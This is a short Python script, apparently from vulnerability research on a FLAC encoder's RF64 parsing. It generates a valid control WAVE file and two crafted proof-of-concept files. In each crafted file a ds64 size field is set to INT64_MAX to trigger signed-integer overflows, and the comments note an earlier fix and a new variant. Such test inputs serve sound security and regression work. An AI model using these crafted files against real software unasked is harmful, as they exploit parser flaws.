# Generates three RF64 WAVE files: a valid control, and two field-mutated PoCs.
# Layout: "RF64" 0xFFFFFFFF "WAVE" | "ds64" size=28 riffSize dataSize sampleCount tableLength | "fmt " 16 | "data" 0xFFFFFFFF | audio
import struct

SR=44100; CH=1; BPS=16; N=100
audio=b''.join(struct.pack('<h',(i%20)*100-1000) for i in range(N))
fmt=struct.pack('<HHIIHH',1,CH,SR,SR*CH*BPS//8,CH*BPS//8,BPS)

def build(riffsize,datasize,samplecount=N,tablelen=0):
    body=b'fmt '+struct.pack('<I',len(fmt))+fmt
    body+=b'data'+struct.pack('<I',0xFFFFFFFF)+audio
    ds64=b'ds64'+struct.pack('<I',28)+struct.pack('<QQQ',riffsize,datasize,samplecount)+struct.pack('<I',tablelen)
    total=4+4+4+len(ds64)+len(body)
    data=b'RF64'+struct.pack('<I',0xFFFFFFFF)+b'WAVE'+ds64+body
    assert len(data)==total
    return data

# control: correct RIFF size = filesize-8
tmp=build(0,len(audio))
riffsize=len(tmp)-8
open('/work/flac-lane/poc/ctl_rf64.wav','wb').write(build(riffsize,len(audio)))
# original PoC (field fixed by d17f0d2f): ds64.riffSize = INT64_MAX  -> (off_t)8+(off_t)value signed overflow on s0
open('/work/flac-lane/poc/poc_orig.wav','wb').write(build(0x7FFFFFFFFFFFFFFF,len(audio)))
# new variant: ds64.dataSize = INT64_MAX -> pad adjustment ds64_data_size++ overflows in s0/s1/HEAD
open('/work/flac-lane/poc/poc_new.wav','wb').write(build(riffsize,0x7FFFFFFFFFFFFFFF))
print('generated')
